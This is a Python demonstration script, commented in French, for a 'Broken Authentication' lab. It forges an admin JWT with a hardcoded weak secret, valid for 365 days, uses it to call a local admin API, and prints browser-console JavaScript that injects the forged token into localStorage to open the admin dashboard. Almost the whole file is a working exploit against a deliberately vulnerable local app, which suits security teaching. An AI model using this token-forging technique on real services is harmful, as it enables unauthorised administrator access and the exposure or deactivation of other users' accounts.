#!/usr/bin/env python3
"""
🔓 SCRIPT DE DÉMONSTRATION AUTOMATISÉE - Broken Authentication
═══════════════════════════════════════════════════════════════

Ce script facilite la démonstration en fournissant :
1. Un token admin forgé prêt à être injecté
2. Des instructions claires étape par étape
3. Des vérifications d'état du système
"""

import time
import jwt
import requests
import json

API_URL = "http://localhost:5000/api"
JWT_SECRET = "broken-auth-secret"

print("\n" + "="*70)
print("🔓 DÉMONSTRATION BROKEN AUTHENTICATION - Guide Automatisé")
print("="*70 + "\n")

# ÉTAPE 1: Vérifier que l'API est accessible
print("📋 ÉTAPE 1 : Vérification du système...")
print("-" * 70)

try:
    response = requests.get(f"{API_URL}/health", timeout=5)
    if response.status_code == 200:
        print("✅ L'API est accessible")
        print(f"   URL : {API_URL}")
    else:
        print("❌ L'API retourne une erreur")
        print(f"   Status: {response.status_code}")
        exit(1)
except Exception as e:
    print(f"❌ Impossible de contacter l'API")
    print(f"   Erreur: {e}")
    print("\n   💡 Solutions:")
    print("      1. Vérifiez que Docker est démarré")
    print("      2. Exécutez: docker-compose up -d")
    print("      3. Attendez 1-2 minutes et réessayez")
    exit(1)

# ÉTAPE 2: Créer le token forgé
print("\n📋 ÉTAPE 2 : Forgeage du token JWT admin...")
print("-" * 70)

payload = {
    "id": "507f1f77bcf86cd799439011",
    "username": "hacker_admin",
    "role": "admin",
    "iat": int(time.time()),
    "exp": int(time.time()) + (365 * 24 * 3600)  # 365 jours
}

admin_token = jwt.encode(payload, JWT_SECRET, algorithm="HS256")

print(f"✅ Token admin forgé avec succès !")
print(f"\n🔑 Votre token admin :")
print(f"   {admin_token}\n")

# ÉTAPE 3: Tester l'accès admin
print("📋 ÉTAPE 3 : Test d'accès aux endpoints admin...")
print("-" * 70)

headers = {
    "Authorization": f"Bearer {admin_token}",
    "Content-Type": "application/json"
}

try:
    response = requests.get(f"{API_URL}/admin/stats", headers=headers, timeout=5)
    if response.status_code == 200:
        stats = response.json()
        print("✅ Accès admin réussi !")
        print(f"   • Total utilisateurs: {stats.get('totalUsers', 0)}")
        print(f"   • Total articles: {stats.get('totalArticles', 0)}")
        print(f"   • Total commentaires: {stats.get('totalComments', 0)}")
    else:
        print(f"⚠️  Status {response.status_code}")
        print(f"   Réponse: {response.text}")
except Exception as e:
    print(f"❌ Erreur lors du test : {e}")

# ÉTAPE 4: Instructions pour l'injection
print("\n" + "="*70)
print("📋 ÉTAPE 4 : Injection du token dans le navigateur")
print("="*70 + "\n")

print("✅ ÉTAPES À SUIVRE :\n")

print("1️⃣  Assurez-vous que vous êtes connecté à http://localhost:3000")
print("   • Si pas connecté, créez un compte et connectez-vous\n")

print("2️⃣  Ouvrez la console du navigateur (appuyez sur F12)")
print("   • Allez dans l'onglet 'Console'\n")

print("3️⃣  Copiez-collez ce code JavaScript :\n")

inject_code = f"""const adminToken = "{admin_token}";
const adminUser = {{
  _id: "507f1f77bcf86cd799439011",
  username: "hacker_admin",
  email: "hacker@admin.com",
  role: "admin"
}};

localStorage.setItem('token', adminToken);
localStorage.setItem('user', JSON.stringify(adminUser));
console.log("✅ Token admin injecté !");"""

print("   " + "\n   ".join(inject_code.split("\n")))

print("\n4️⃣  Appuyez sur Enter")
print("   • Vous devez voir : ✅ Token admin injecté !\n")

print("5️⃣  Accédez au dashboard admin :")
print("   • Navigateur : http://localhost:3000/admin.html")
print("   • Ou cliquez sur 'Dashboard' dans le menu\n")

print("="*70)
print("🎯 Résultats attendus :")
print("="*70)
print("✅ Vous êtes connecté en tant que: hacker_admin")
print("✅ Vous avez accès au Dashboard Admin")
print("✅ Vous pouvez voir tous les utilisateurs et leurs emails")
print("✅ Vous pouvez deactivate n'importe quel utilisateur")
print("✅ La vulnérabilité est démontrée ! 🚀\n")

print("="*70)
print("⚠️  INFOS DE SÉCURITÉ :")
print("="*70)
print("• Ce token reste valide 365 JOURS")
print("• Permet un accès complet en tant qu'admin")
print("• Peut être utilisé sur n'importe quel appareil")
print("• Aucune authentification supplémentaire requise\n")

print("="*70)
print("✨ Démonstration terminée !")
print("="*70 + "\n")
